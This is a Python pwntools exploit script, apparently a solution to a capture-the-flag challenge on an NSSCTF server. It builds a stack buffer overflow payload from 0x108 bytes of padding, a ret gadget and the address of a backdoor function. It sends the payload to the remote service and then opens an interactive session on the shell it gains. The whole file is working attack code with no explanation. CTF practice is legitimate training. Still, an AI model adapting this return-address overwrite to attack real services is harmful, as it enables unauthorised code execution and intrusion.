from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node5.anna.nssctf.cn', '25116')

# bin_sh = 0x402044
backdoor = 0x4011CA
ret_ = 0x40101a
# 0x100 + 8
payload = flat(b'a' * (0x100 + 0x8), ret_, p64(backdoor))

p.sendline(payload)
p.interactive()